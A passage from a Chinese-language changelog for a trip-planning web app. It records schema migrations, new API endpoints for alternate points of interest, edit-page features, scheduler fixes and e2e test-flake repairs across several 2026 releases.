- **Migration 0058** `trip_entries.entry_pois_version INTEGER NOT NULL DEFAULT 0` — OCC（樂觀並發控制）dedicated counter，僅 multi-POI mutating helpers bump（setMaster / addAlternate / removeAlternate / reorderAlternates + syncEntryMaster entry-create paths），PATCH /entries note/time edit **不** 觸碰，避免 cross-mutation false-positive。
- **4 個新 API endpoints**：
  - `PATCH /api/trips/:id/entries/:eid/master` — 設為首選 POI（含 alt → master swap 或 INSERT 新 master）
  - `POST /api/trips/:id/entries/:eid/alternates` — 加入備案 POI
  - `DELETE /api/trips/:id/entries/:eid/alternates/:poiId?entryPoisVersion=...` — 移除備案
  - `PATCH /api/trips/:id/entries/:eid/alternates/reorder` — 重排備案順序
  - 全部含 OCC token (`entryPoisVersion`)，409 STALE_ENTRY 表示 client 應 refetch `/days/:num` 拿 fresh token 後重試
- **`functions/api/_entry_pois.ts`** helper：setMaster / addAlternate / removeAlternate / reorderAlternates / syncEntryMaster / getEntryPoisVersion，封裝 D1 batch + UNIQUE collision routing + temp_order swap idiom + dual-write Phase 1 (trip_entries.poi_id 同步維護)。
- **GET /api/trips/:id/days/:num** response 加 `master` + `alternates` + `entryPoisVersion` 三欄（`_merge.ts` fetchEntryPoisByEntries Promise.all join + version seed from trip_entries.entry_pois_version）。Phase 1 dual-response：legacy `poi` + `poi_id` 保留，frontend selector fallback chain `getEntryMaster(entry)` / `getEntryMasterPoiId(entry)` 處理過渡期。
- **EditEntryPage** 新增 alternates section（V1 compact + expandable list）：master swap confirm modal、加備案（從搜尋 / 從收藏）、刪除備案、上下重排、刪除整個 stop。8-state matrix 涵蓋 loading / error / empty / pending 各場景。409 STALE_ENTRY auto-refresh + retry once，且加 cross-tab safety check — 若 refresh 後 master 已被其他 tab 改變，**abort** retry 並顯示「此 stop 已被改成 X，請重新確認」（避免 silent overwrite）。
- **GET /api/trips/:id/entries/:eid** response 加 `entryPoisVersion` 欄位（round 9 — 之前只回 `id / dayId / title`），讓 frontend recovery 路徑不必再 refetch 整個 day blob。
- **`src/types/trip.ts`** Entry 加 `master` / `alternates` / `entryPoisVersion`，舊 `poi` / `poiId` 標 `@deprecated`（Phase 1 dual-read，Phase 2 = v2.27.1 DROP）。

### Changed

- **PUT /api/trips/:id/entries/:eid/poi-id** 接受可選 `entry_pois_version` / `entryPoisVersion` body field 做 OCC check（之前 cross-tab swap 會 silently lost update）。`poi_id: null` 改 explicit 拒絕 — v2.27.0 invariant「每 entry 至少 1 master POI」，要清空走 DELETE /entries。
- **PUT /api/trips/:id/days/:num** alt-restore 邏輯改 per-OLD-entry snapshot + claim-once mapping（之前 keyed by master_poi_id 在多 entries 共享同 master POI 場景會 collapse snapshot 互換 alternates）。同步 bump `entry_pois_version` 讓 outstanding tokens 失效。

### Performance

- `fetchEntryPoisByEntries` 用 Promise.all 並行 — 多 1 SELECT 但同 RTT。
- 每 mutation +1 SQL statement (UPDATE entry_pois_version + 1) — D1 batch limit 100 仍餘量。
- migration 0058 ADD COLUMN DEFAULT 0 為 metadata-only（SQLite ≥3.35 / D1）— 既有 trip_entries rows 不重寫。

### Security

- ALLOWED_FIELDS whitelist 排除 entry_pois_version，PATCH /entries body 帶該 field 不能 mass-assign（test 鎖住）。
- STALE_ENTRY error response 不洩漏 token format / 中英混用（round 7 fix）。

### Migration / Deploy Order

1. Apply migration 0057 + 0058 (`wrangler d1 migrations apply DB --remote`)
2. Wait ~30s for propagation
3. Merge PR → CF Pages auto-deploys backend + frontend
4. Verify GET /api/trips/:id/days/:num response 含 `master` / `alternates` / `entryPoisVersion`
5. Rollback：必須先 revert backend deploy 再 run `migrations/rollback/0058_*.sql` + `0057_*.sql`（current backend reads entry_pois_version exclusively；DROP COLUMN without revert → hard 500 on all day GETs）

### Tests

- 42 entry-pois integration tests（master swap / alt CRUD / reorder / OCC / UNIQUE routing / dual-write / Phase 1 fallback / cross-mutation isolation / mass-assignment）
- 17 days-num integration tests（含 v2.27.0 alt preservation single-entry + shared-master regression）
- 5 migration 0058 unit tests（schema / DEFAULT / monotonic / isolation / upper bound）
- 既有 segments-patch + entries + days + unit tests pass，無 regression

## [2.26.4] - 2026-05-11

**EditEntryPage 加 trip name 顯示 + 變更景點入口（mockup V1 sign-off）。**

### Added

- **TitleBar inline trip name**：TitleBar 標題從固定「編輯景點」改為「編輯景點 · {trip name}」。透過新增 `apiFetch<TripMeta>('/trips/${tripId}')` 取 trip meta，silent 失敗 fallback 為單純「編輯景點」不擋頁面 load。Mobile 走 TitleBar 既有 `text-overflow: ellipsis`，trip name 過長會截斷但「編輯景點」保留。
- **POI 卡右側「變更景點」icon button**：44×44 swap icon button（`swap-horizontal` 新增到 Icon sprite），click 後 navigate 到既有的 `/trip/:tripId/stop/:entryId/change-poi`（`ChangePoiPage` 已建好只是無入口）。Touch target 達 DESIGN.md ≥44px 標準，aria-label「變更景點」+ hover terracotta accent。
- Mockup：`/tmp/EditEntryPage-trip-name-change-poi-variants.html` V1 Compact（user sign-off 2026-05-11）

### Tests

- 3 個新 unit case in `tests/unit/edit-entry-page.test.tsx`：
  - TitleBar 顯示「編輯景點 · {trip name}」
  - trip meta 還沒載入 → 不擋頁面、fallback 為「編輯景點」
  - POI 卡 swap button click → navigate 到 change-poi route（含 aria-label 驗證）

## [2.26.3] - 2026-05-11

**修 v2.26.0 EditEntryPage 一半畫面不顯示的 bug — snake_case vs camelCase API 讀取錯誤。**

### Fixed

- **`src/pages/EditEntryPage.tsx` 讀錯 API 欄位 case**：`functions/api/_utils.ts:json()` 自動 deepCamel response，real API 回 `{ id, dayId, startTime, endTime, poiId, ... }`，但前端 interface + 所有讀取點都用 snake_case (`entry.day_id` / `entry.start_time` / `entry.end_time`)。連鎖效應：
  - 起訖時間 input 永遠空白（even if entry has time in DB）
  - `dayId` undefined → days lookup 找不到 day → `poiInfo` + `prevEntry` 都 null → POI 摘要卡 + 從上一站移動 section 完全不 render
  - 只有備註 textarea 能用 → user 反映「編輯景點功能不完全」
- **Why CI 沒抓到**：`tests/unit/edit-entry-page.test.tsx` 的 ENTRY / DAYS / DAY_DATA fixture 也用 snake_case 跟前端 code 一致 → mock 自己騙自己，test pass production fail。
- **修法**：(1) interface + 所有讀取點改 camelCase (2) test fixture 改 camelCase 對齊 real API 防 regression。PATCH 寫入 body 仍用 snake_case（對齊 backend `ALLOWED_FIELDS`），未改。

## [2.26.2] - 2026-05-11

**修 v2.26.0 EditEntryPage 切 mode 後 min 沒重算的 bug。**

### Fixed

- **`PATCH /api/trips/:id/segments/:sid`：mode=driving/walking 不帶 min → backend 自動 call Google Routes 重算 min + distance_m，source='google'**。
  - User observation：v2.26.0 EditEntryPage 切 mode 後 timeline 顯示「步行 17 min / 9.3 km」，17 min 是 driving 時間（walking 9.3 km 應 ≈ 110 min）。
  - Root cause：原邏輯註解「user override mode 不重算 min，以手動覆寫優先為準」實際上反了 — segmented control 只送 `{ mode }`（無 min），backend 保留舊 mode 的 min。
  - 行為矩陣：
    | mode | user 帶 min？ | 結果 |
    |------|--------------|------|
    | transit | 必填 | source='manual', 用 user 值 |
    | driving/walking | 帶 | source='manual', 用 user 值 |
    | driving/walking | 不帶 | **call Google Routes 重算**, source='google' |
    | driving/walking | 不帶 + coords 缺 | fallback：只改 mode，保留舊 min |
  - 4 個新 regression test（`tests/api/segments-patch.integration.test.ts`）：driving→walking 重算、walking→driving 重算、manual override 不重算、coords 缺 fallback。

## [2.26.1] - 2026-05-11

**daily-check scheduler 韌性升級 — `.env.local` multi-line parser + LaunchDaemon 遷移。**

### Fixed (Scheduler)

- **`.env.local` multi-line value parser**：`scripts/lib/scheduler-common.sh` 原本用 `while IFS= read -r line` 讀 .env.local，遇到 single-quoted JSON 跨多行的值（例：`GOOGLE_CLOUD_SA_KEY` 的 `private_key` 字段）會把每行 base64 切片當獨立 `KEY=VALUE` export → zsh 丟「not an identifier」+ `set -eo pipefail` 中止 → `daily-check-scheduler.sh` 連 LOG_FILE 都還沒建就死，沒 Telegram 也沒 log。
- 觀察：2026-05-11 06:13 launchd fire 觸發此 bug，`.context/daily-check-stderr.log` 記到 export 失敗。
- 修法：新增 `scripts/lib/load-env.mjs` — 用 `dotenv@16`（已支援 multi-line single-quote）parse，輸出 bash ANSI-C `$'...'` quoting 的 `export` 指令；scheduler-common.sh 改用 `eval "$(node load-env.mjs)"`。同時 emit 時校驗 key 必須匹配 `^[A-Za-z_][A-Za-z0-9_]*$`，非法 key 直接 skip 不 export。
- 測試：`tests/unit/load-env-script.test.ts` 8 cases — 簡單 KEY=VALUE / comment+空行 / shell metachar (`< > & |`) / multi-line single-quoted（regression test for `GOOGLE_CLOUD_SA_KEY`）/ 單引號 ANSI-C escape / backslash+newline / 缺 path / path 不存在。

### Added (Scheduler)

- **LaunchDaemon 遷移**：`com.tripline.daily-check` 從 LaunchAgent (`~/Library/LaunchAgents/`) 改 LaunchDaemon (`/Library/LaunchDaemons/`)。
- 動機：2026-05-07~05-10 連 4 天 LaunchAgent 沒 fire（Mac mini 從未睡過 + uptime 29 天 + sleep=0 + user 一直 logged in，`pmset -g log` 零 Sleep/Wake event），但 `launchctl print` 顯示 `runs=8` 對齊 filesystem 上 4/30-5/6 + 5/11 = 8 次，5/7-5/10 launchd **真的沒 fire**。最可能原因是 user-tier LaunchAgent 被 macOS XPC activity throttling 節流。LaunchDaemon 跑在 system domain，不受 user session / XPC throttle 影響。
- 新增 `scripts/com.tripline.daily-check.plist`（LaunchDaemon plist，UserName=ray 讓 process 仍以 user 身分跑，env 帶 PATH/HOME/USER/LANG）。
- 新增 `scripts/install-daily-check-launchdaemon.sh`：(1) bootout 舊 LaunchAgent (2) 備份舊 plist (3) bootout 舊 LaunchDaemon if any (4) copy + chown root:wheel + chmod 644 (5) bootstrap (6) 印狀態驗證。Idempotent 可重複跑。
- 用法（需 sudo，在 mac mini 上跑）：`bash scripts/install-daily-check-launchdaemon.sh`

## [2.26.0] - 2026-05-11

**EditEntryPage — 全頁編輯 entry 起訖時間 + 從上一站移動方式 + 備註。**

### Added (Schema)

- **Migration 0056**：`trip_entries` 加 `start_time` / `end_time` TEXT cols。Backfill 既有 `time` 欄：
  - `"HH:MM-HH:MM"` → split 成兩欄
  - `"HH:MM"` → start_time = HH:MM, end_time = NULL
  - NULL/empty → 兩欄 NULL
  - **不 drop** legacy `time` col（dual-write 觀察期；後續 migration 0057 再 drop）

### Added (Frontend)

- 新增 `src/pages/EditEntryPage.tsx` — fullpage 編輯 entry。Route `/trip/:tripId/stop/:entryId/edit`。
  - **Layout**：AppShell + sticky TitleBar（左 ← back / 中 title / 右 `<TitleBarPrimaryAction>` 儲存）
  - **三 sections**：時間（兩 time inputs + 停留分鐘 chip）/ 從上一站移動（segmented control driving/walking/transit + transit min input + lock pill + 重設為自動）/ 備註（textarea + counter + Markdown）
  - **儲存策略**：dirty.entry → PATCH /entries body { start_time, end_time, note }；dirty.segment → PATCH /segments body { mode, min }；並行送 + 失敗保留 dirty 值 + toast「已儲存」
  - **取消保護**：dirty 跳 ConfirmModal「丟棄變更」
  - **Keyboard shortcuts**：⌘+S / ⌘+Enter 儲存 · Esc 取消
- 新增 route `/trip/:tripId/stop/:entryId/edit` 在 `src/entries/main.tsx`
- `TimelineRail` toolbar pencil 按鈕改 navigate 到 EditEntryPage（取代既有 inline note edit 入口；testid 從 `timeline-rail-edit-note-N` 改為 `timeline-rail-edit-N`）。**inline note edit 仍保留** — 點 `tp-rail-note-value` 仍可快速編。

### Changed (Backend)

- `functions/api/trips/[id]/entries/[eid].ts`（PATCH）：
  - `ALLOWED_FIELDS` 加 `start_time`、`end_time`
  - **dual-write**：body 帶 `start_time`/`end_time` → 寫入 + compose `time`；body 帶 legacy `time` → 解析回填 `start_time`/`end_time`
  - 加 format validation（HH:MM regex）+ start < end 驗證
- `functions/api/trips/[id]/days/[num].ts`（PUT）：INSERT trip_entries dual-write
- `functions/api/trips/[id]/days/[num]/entries.ts`（POST）：dual-write
- `functions/api/trips/[id]/entries/[eid]/copy.ts`：dual-write（copy source 的 start_time/end_time）
- `functions/api/poi-favorites/[id]/add-to-trip.ts`：4-field 純時間驅動 → 直接寫 start_time/end_time + 同步 time
- `functions/api/trips/[id]/audit/[aid]/rollback.ts`：`trip_entries` `TABLE_COLUMNS` 加 `start_time`、`end_time`

### Changed (TypeScript)

- `src/components/trip/TimelineEvent.tsx`：`TimelineEntryData` 加 `start_time` / `end_time` 欄位（v2.26.0 新 path 用）

### Tests

- `tests/api/entries.integration.test.ts`：6 個新 test
  - PATCH start_time + end_time → 同步 compose time
  - PATCH 只給 start_time → end_time 從現值繼承
  - PATCH legacy time `HH:MM-HH:MM` → 同步寫 start/end
  - PATCH legacy time `HH:MM` → end_time = NULL
  - 無效 start_time format → 400
  - start_time >= end_time → 400
- `tests/unit/edit-entry-page.test.tsx`（新檔）：12 tests 涵蓋初始 render / 驗證 / 儲存 dispatch / 取消保護
- `tests/unit/timeline-rail-toolbar-pencil.test.tsx`：更新 pencil 行為從 inline edit → navigate
- `tests/e2e/qa-flows.spec.js`：QA Flow 6 改用 `timeline-rail-note-value-N` 觸發 inline edit（pencil 改 navigate）

### Mockup

- `docs/design-sessions/2026-05-11-entry-time-segment-mode-edit.html`（v4 fullpage final）

### Migration ops

- Apply order：CF Pages auto-deploy workflow parallel run migration + CF Pages build。`start_time`/`end_time` 為 nullable，舊 backend 不會 break；可放心 merge。

### 關聯

- TravelPill v2.24.0 tap-switch 保留（不動 `TravelPillDialog`）— EditEntryPage 走「編」按鈕入口；兩個入口並存，pill 用於 timeline 上快速切，page 用於詳細編輯（含時間 + 備註）。

## [2.25.5] - 2026-05-10

**`trip_pois.hours` DROP COLUMN — hours 純 `pois` master + tp-* skills 改走 Place Details API。**

### Changed (Schema)

- **Migration 0055**：`UPDATE pois SET hours = (latest trip_pois.hours)` backfill（COALESCE，不覆蓋既有 `pois.hours`）→ `ALTER TABLE trip_pois DROP COLUMN hours`。`pois.hours` 自始就在（migration 0014），`trip_pois.hours` 是冗餘的 user override（hours 是 POI 客觀屬性，不會因 trip 而異）。
- **Deploy 順序（hard rule）**：必須**先 merge PR + deploy backend**，再 apply migration。順序顛倒會讓既有 prod backend `INSERT INTO trip_pois (..., hours, ...)` 觸發 SQL fail。

### Changed (Backend)

- `functions/api/trips/[id]/days/_merge.ts`：`hours: tp.hours ?? poi.hours` → 純 `hours: poi.hours`。
- `functions/api/trips/[id]/trip-pois/[tpid].ts`：`ALLOWED_FIELDS` 移除 `'hours'`，加入 `POI_MASTER_ONLY_FIELDS` 自動 dispatch 到 `PATCH /pois/:id`。
- `functions/api/trips/[id]/entries/[eid]/trip-pois.ts` POST：`body.hours` 透過 `findOrCreatePoi` 寫進 `pois.hours`，`INSERT INTO trip_pois` 不再含 hours col。
- `functions/api/trips/[id]/days/[num].ts` PUT：hotels[].hours 同上路徑寫 pois master。
- `functions/api/trips/[id]/audit/[aid]/rollback.ts`：`trip_pois` `TABLE_COLUMNS` 移除 `'hours'`。

### Changed (Skills)

- `tp-search-strategies/SKILL.md`：**完全重寫**。第一原則改為「用 backend `POST /api/pois/{id}/enrich`，不爬網頁」。Backend 直接打 Google Place Details API 取 rating/address/phone/hours/business_status。Anti-pattern 表新增禁止 `/browse` Google Maps + WebSearch 拼湊。
- `tp-shared/references/poi-spec.md`：新增「POI 補資料策略（migration 0051+ 後 v2.23.0）」section，trip_pois override 表移除 hours，hours 註記 Place Details API `weekday_descriptions` 已含**全週時段 + 公休日**（「星期三: 休息」），不需另外處理定休日欄位。
- `.codex/` 鏡像同步。
- `CLAUDE.md` Naming history 加 v2.25.5 紀錄。

### Tests

- `tests/api/trip-pois.integration.test.ts`：新增 `PATCH hours → dispatch 到 pois master (migration 0055)` test，鏡像既有 price dispatch test pattern。

### Rationale

POI 補資料先前同時存在三條路徑（Place Details API enrich、`/browse` Google Maps、WebSearch），各自品質不一且容易讓 LLM 自由選擇成本最高的方法。本次把 skill spec 收斂到單一路徑（`POST /api/pois/{id}/enrich`），backend 集中管理 quota / API key，`weekday_descriptions` 結構化資料把公休日語意一併解決，trip_pois.hours override 失去意義 → DROP。

## [2.25.4] - 2026-05-10

**`pois.price` schema migration phase 1：把餐廳定價從 `trip_pois` 移到 `pois` master。**

### Changed (Schema)

- **Migration 0054**：`ALTER TABLE pois ADD COLUMN price TEXT` + COPY 既有 `trip_pois.price` → `pois.price`（5 筆，同 poi 多筆衝突取最新 `updated_at`）。**不 drop** `trip_pois.price`（migration 0055 觀察期後才 drop）。
- 餐廳定價是客觀屬性（不會因 trip 而異），原本放 `trip_pois` override 是 schema misalignment。搬到 `pois` master 讓多個 trip 共用同一筆 price 資料。

### Changed (Backend)

- `functions/api/_poi.ts`：`FindOrCreatePoiData` 加 `price` 欄位；`COALESCE_FIELDS` 加 `'price'`；`INSERT INTO pois` 含 price col。
- `functions/api/pois/[id].ts`：`ALLOWED_FIELDS` 加 `'price'`。
- `functions/api/trips/[id]/trip-pois/[tpid].ts`：`ALLOWED_FIELDS` 移除 `'price'`，加入 `POI_MASTER_ONLY_FIELDS` 自動 dispatch 到 `PATCH /pois/:id`。
- `functions/api/trips/[id]/entries/[eid]/trip-pois.ts` POST：`body.price` 透過 `findOrCreatePoi` 寫進 `pois.price`，`INSERT INTO trip_pois` 不再含 price col。
- `functions/api/trips/[id]/days/[num].ts` PUT：restaurants[].price 同上路徑寫 pois master。
- `functions/api/trips/[id]/days/_merge.ts`：dual-read `price: poi.price ?? tp.price`（觀察期保險，舊 trip_pois.price 資料仍可讀；migration 0055 後簡化）。

### Changed (Skills)

- `tp-shared/references/poi-spec.md`：`price` 從 trip_pois override 區搬到 pois master 區，restaurant 建議欄位加 **price**。`.codex/` 鏡像同步。
- `CLAUDE.md` Naming history 加 v2.25.4 紀錄。

### Tests

- `tests/api/pois.integration.test.ts`：PATCH /pois/:id 接受 `price` + DB 寫入驗證。
- `tests/api/trip-pois.integration.test.ts`：
  - POST /trip-pois 帶 price → 寫 `pois.price` 不寫 `trip_pois.price`
  - PATCH /trip-pois/:tpid 帶 price → dispatch 到 pois master

### Migration ops

- `wrangler d1 migrations apply trip-planner-db --remote` 已先於 PR merge 前執行（CLAUDE.md memory：先 apply migration 再 merge PR）。5 筆 prod trip_pois.price 已 copy 到 pois.price。

## [2.25.3] - 2026-05-10

**Trip overview timeline 對齊 mockup（terracotta-preview-v2.html）+ tp-* skill 改回 /browse + WebSearch 爬 Google Maps。**

### Changed (UI)

- `src/components/trip/DaySection.tsx` + `TimelineRail.tsx` + `TimelineEvent.tsx` + `TravelPill.tsx`：對齊 mockup hero rail / row tint / connector / pill 樣式。
- `css/tokens.css`：移除 `.ocean-day` 大片暖色 wrapper bg（legacy `#tripContent section` 規則被 `:not(.ocean-day)` 排除），row 內仍保留底色。
- expanded panel margin 改 `4px 0 8px 110px`、travel pill 顯示順序改「分鐘 → 距離」、distance 整 km 不帶 `.0`、hotel sub-line 不顯示 rating（mockup design choice）。
- `src/lib/timelineUtils.ts` `deriveTypeMeta`：`poi.type` 優先 over 文字 keyword 判斷 icon。

### Fixed

- `src/lib/mapDay.ts`：補 v2.19.x col rename（`poi.googleRating` → `poi.rating`）+ v2.23.0 新增 `travelData.distanceM` field 兩處 stale 對映，導致 frontend 拿不到評分 / 距離。

### Changed (skills)

- 8 個 tp-* skill 文件改回爬 Google Maps：`tp-shared/references/poi-spec.md` 重寫「Google Maps 爬取策略 (all fields)」/browse-first + WebSearch fallback step-by-step；`tp-search-strategies` 補回 rating / hours / phone / website / address / business_status 各欄位流程；6 個 tp-* SKILL.md（`tp-create` / `tp-edit` / `tp-patch` / `tp-rebuild` / `tp-quality-rules` / `tp-check`）frontmatter 拿掉 v2.23.0 update note。
- `.codex/` 鏡像同步（8 檔）。
- 注意：backend Place Details API 仍在運作，這是 LLM workflow 層級調整，不動 production code。

### Tests

- `tests/unit/timelineUtils.test.ts`：補 `deriveTypeMeta` poi.type 優先 over keyword + distance integer formatting case。

## [2.25.1] - 2026-05-09

**修「由網頁加入的景點」沒有起訖時間 + 缺 icon 兩個 bug。**

### Fixed

- `src/lib/timelineUtils.ts` `deriveTypeMeta` 回傳 icon name 對齊 `Icon.tsx` ICONS registry：
  - `'fork-knife'` → `'utensils'`（用餐）
  - `'walk'` → `'walking'`（散步）
  - 過去這兩個未註冊名讓 `<Icon>` 靜默 return null（line 130），entry 顯示「空白匡線」。任何 `entry.travel.type === 'walking'` 都中標。
- `src/components/shared/Icon.tsx`：新增 `'coffee'` SVG（Material `local_cafe` 風格），讓 cafe / 休息 entry 有圖示。
- `src/pages/AddPoiFavoriteToTripPage.tsx` direct mode（從 /explore + 加入行程）：
  - `time` 欄位前端送錯名 — 之前送 `startTime` / `endTime` 兩欄位，但 `functions/api/trips/[id]/days/[num]/entries.ts` POST 只認 `body.time`（"HH:MM-HH:MM" 單欄位）→ time 永存 null。
  - 改成 `time: \`${startTime}-${endTime}\`` 或 `undefined`（兩者都空時）。
- 同步補 VERSION file 到 2.25.1（v2.25.0 commit 漏 bump VERSION 造成的 drift）。

### Tests

- `tests/unit/timelineUtils.test.ts`：新增 ICONS registry 完整性 regression guard — 確保 `deriveTypeMeta` 所有回傳 icon name 都在 registry 裡，防止再次 silent-null。
- `tests/unit/poi-favorite-add-to-trip-form.test.tsx`：新增 direct mode 2 個 case — `time="HH:MM-HH:MM"` 正確 join + 兩欄位都空時 `time` omitted。

## [2.25.0] - 2026-05-07

**Sidebar / Trip card / Chat 帳號顯示一致化：avatar initial 改用「帳號名稱」第一字母（不是 email）。**

### Changed

- `src/components/shell/DesktopSidebar.tsx`：
  - 移除 sidebar 底部 account card 的 email 行（個人資訊保留在 `/account` hero）
  - 移除 sidebar 底部 ThemeToggle（切換移到 `/account → /settings/appearance`）
  - 簡化 `.tp-account-body` CSS（單一 child 不需 flex column / gap）
- `src/pages/TripsListPage.tsx`：trip card avatar initial 自己的 trip 用 `user.displayName.charAt(0)`，他人 trip 仍 fallback email[0]（後端 trips list 沒帶 owner displayName）
- `src/pages/ChatPage.tsx`：
  - 自己訊息也 render avatar（先前只 other-user 有），用 `user.displayName.charAt(0)`
  - 他人訊息 avatar + sender label 用後端 `submittedByDisplayName` (LEFT JOIN users)，fallback email local part
  - 樂觀 POST 帶 `submittedByDisplayName` 給 optimistic bubble 立即顯示正確 initial

### Backend

- `functions/api/requests.ts` GET：`SELECT r.*, u.display_name AS submitted_by_display_name FROM trip_requests r LEFT JOIN users u ON u.email = r.submitted_by`
- `functions/api/requests/[id]/index.ts` GET：同樣 LEFT JOIN
- 影響：chat-messages 列表 + single request 都會帶 sender displayName

### Tests

- `tests/unit/desktop-sidebar.test.tsx`：email 斷言改 `not.toContain`
- `tests/unit/desktop-sidebar-connected.test.tsx`：email 斷言改 `not.toContain`，displayName fallback test 改 partial match

### Verified

- tsc clean (frontend + functions)
- 1429/1429 unit tests + 607/607 API tests green

## [2.24.6] - 2026-05-07

**fix(test): drag-flows :73 + :100 改用 atomic native `scrollIntoView` via
`evaluate()`，補足 v2.24.5 over-correction。**

### Fixed

v2.24.5 完全刪 `scrollIntoViewIfNeeded` → off-screen 元素 mobile-chrome :73
`getBoundingClientRect` 回 0x0 + mobile-safari :100 `focus()` fail（off-screen
不可 focus）。

修正：用 `firstGrip.evaluate((el) => { el.scrollIntoView(...); ... })` atomic
scroll + measure。Native `scrollIntoView` 不會經過 Playwright 的 stability 等
待 → 不踩 React useEffect re-render race（webkit "Element not attached"）；同
時又能保證元素 in-viewport → `getBoundingClientRect` 正確 + `focus()` 可靠。

### Verified

- 5/5 consecutive mobile-chrome :73 通過
- 5/5 consecutive mobile-safari :100 通過
- 完整 mobile-chrome 43/44 + mobile-safari 43/44，0 fail

### Notes

- 純 test 修正，無 src / API / migration 變更
- v2.24.0 sprint chronic flake hunt 真正最終收尾（v2.24.4 root cause + v2.24.5
  trade-off + v2.24.6 atomic fix）

## [2.24.5] - 2026-05-07

**fix(test): drag-flows.spec.js:73 mobile-safari `scrollIntoViewIfNeeded`
intermittent flake — webkit + sticky/transform 容器內 React useEffect
re-render race condition。**

### Fixed

- `tests/e2e/drag-flows.spec.js:73` 刪掉 `firstGrip.scrollIntoViewIfNeeded()`
  call。Test 只測 grip dimensions（24x24 tap target），`getBoundingClientRect`
  對 off-screen 元素也 work，不需要先 scroll into view
- v2.24.4 (chronic flake fix) 之後 sole remaining mobile-safari flake，5/5
  consecutive runs 通過 + 完整 mobile-safari/mobile-chrome suite 各 43/44 ✓
- 刪 scrollIntoView 後 webkit 不再踩 React useEffect re-render 中觸發
  "Element is not attached to the DOM" intermittent error

### Notes

- 純 test code 變更（4 行刪 + 4 行 comment 增加），無 src / API / migration
- 這是 v2.24.0 sprint chronic flake hunt 收尾。完整 chronic flake history：
  - **Before**：23 連續 master CI runs fail，每 run 8 specs × 2 mobile browsers 同樣 fail
  - **v2.24.4**：root cause `.app-shell-main` 全時 `will-change: transform` 變
    stacking context → bottom-bar pointer events 被 nav 攔截 → 8→1 fail (87.5%)
  - **v2.24.5 (this)**：webkit-only `scrollIntoView` race → 1→0 fail
- 預期之後 master CI 連續綠，retry --failed 不再需要

## [2.24.4] - 2026-05-07

**fix(shell): 修 22+ master CI runs chronic mobile e2e flake — `.app-shell-main`
全時 `will-change: transform` 變 stacking context 害 sibling bottom-nav 蓋過
form bottom-bar pointer events。**

### Fixed

- `.app-shell-main` 從 base CSS 拿掉 `will-change: transform`，改成只在
  `[data-pulling="true"]` 時 enable
- Root cause：`will-change: transform` 永久 enable 讓 main 變 stacking context +
  containing block for `position: fixed` descendants。內部 `.tp-page-bottom-bar`
  (z=210) 被 scope 到 main 內部，main 整體 z auto < `.app-shell-bottom-nav`
  (z=200) → mobile 上 form confirm button 永遠被 nav 蓋掉，pointer events 被
  攔截
- Bisect 顯示：PR #480（pull-to-refresh feat 2026-05-05）引入此 regression，
  之後 22+ master CI runs 連續 mobile-chrome / mobile-safari fail
  - `add-stop-page.spec.js:73` 自訂 tab 缺 title 點完成 → inline error
  - `drag-flows.spec.js:73,80,96,102` mobile grip handles touch / keyboard a11y
  - `qa-flows.spec.js:208,226` Flow 5 編輯行程 bottom button → PUT
  - `qa-flows.spec.js:264,284` Flow 7 移動景點 cross-day → PATCH

### Verified

- Local full e2e：mobile-chrome 43/44 + mobile-safari 43/44 + chromium 44/44，
  0 fail（之前 mobile 8 fail × 2 browsers）
- Pulling 期間 `will-change` 仍 enable（GPU layer hint 不損效能）

### Notes

- 純 CSS 1 行變更（move `will-change` 從 base 到 `[data-pulling="true"]`），無
  React / API / migration 變更
- 預期之後 master CI 不再連續 mobile e2e flake fail

## [2.24.3] - 2026-05-07

**v2.24.0 sprint Phase δ：tp-* skill files 切換到 segments path（recompute-travel endpoint）。**

### Changed

- `.claude/skills/tp-shared/references/modify-steps.md` — §4 travel 重算改述：
  - 結構動完後呼叫 `POST /api/trips/:id/recompute-travel?day=N|all`，backend 跑 1km gate
    + Google Routes 自動寫 trip_segments
  - `PATCH /entries/:eid` API 表格 row 加 **禁止寫 `travel_type/desc/min`** 規則
  - `PUT /days/:N` 註明 `travel: {...}` 巢狀為 backwards-compat dual-write，Phase ε 後忽略
  - 加新 row：「重算 travel」(`POST /recompute-travel`) + 「手動覆寫 segment」(`PATCH /segments/:sid`)
  - 移除舊指引「Haversine + ~30km/h 在 client 算後 PATCH」，改為**明文禁止**
- `tp-create/SKILL.md` — 加 step 8b：Phase 1 所有天 PUT + location 補完後呼叫
  `POST /recompute-travel?day=all` 一次
- `tp-edit/SKILL.md` — step 7 改述：插入 / 移除 / 替換 / 改 location / 餐廳首選變動 →
  呼叫 `recompute-travel?day={受影響天}`
- `tp-rebuild/SKILL.md` — step 6 改述：所有結構修正完成後 `recompute-travel?day=all`
- `tp-patch/SKILL.md` — step 10 改述：location 補齊後 `recompute-travel?day=all`
- `tp-request/SKILL.md` — step f2 改述：companion 動完結構後 `recompute-travel?day={天}`

### Mirrored

- 同步 6 個檔到 `.codex/skills/tp-{shared,create,edit,rebuild,patch,request}/`
  （Codex CLI parallel invocation path）

### Notes

- **Behavioural change**：v2.23 前 skill 自己跑 Haversine + ~30km/h 估計算後 PATCH
  flat fields；v2.24.0+ 改交 backend 跑 1km gate + Google Routes API + 寫 segments
- 純 docs change，無 code 變更，無 migration、API、test 影響
- Phase ε（DROP `trip_entries.travel_*`）後 PUT /days 巢狀 travel 仍然會被 ignore
  silently — 不阻斷舊 client 但 segments 才是 SoT

## [2.24.2] - 2026-05-07

**v2.24.0 sprint γ.1：TimelineRail 接 segments fetch + pass to TravelPill。**
γ.0 ship 的 TravelPill tap-switch UI 是 dormant scaffold；本次接線後使用者
真的看到可點 pill + 開 dialog 切換 mode。

### Added

- `src/hooks/useTripSegments.ts` — fetch GET `/api/trips/:id/segments` 後 build
  Map indexed by `${fromEntryId}-${toEntryId}` 給 TimelineRail render loop O(1)
  lookup。Listen `tp-segment-updated` + `tp-entry-updated` event 自動 re-fetch
  （PATCH 完 / entry sort_order 變動 / recompute-travel 完 → segments fresh）。
  Empty/null tripId → no fetch，failure → silently 留 empty map（caller graceful
  degrade，TravelPill 退回 v2.23 唯讀渲染）。

### Changed

- `src/components/trip/TimelineRail.tsx` — 接線 useTripSegments(tripId)，render
  loop 為每對 (prev, curr) entry 從 segmentMap 取對應 row，並把 `segment +
  tripId + fromName + toName` props 傳給 TravelPill。Backwards compat：
  segment 沒對到（migration 沒跑 / 新 entry 還沒 recompute）但 entry.travel
  legacy 仍存在 → fallback 用 travel obj 唯讀渲染。

### Tests

- `tests/unit/timeline-rail-segments-wiring.test.tsx`（7 tests）— 驗 hook
  call passes tripId、segmentMap → TravelPill button render、modeSource=user
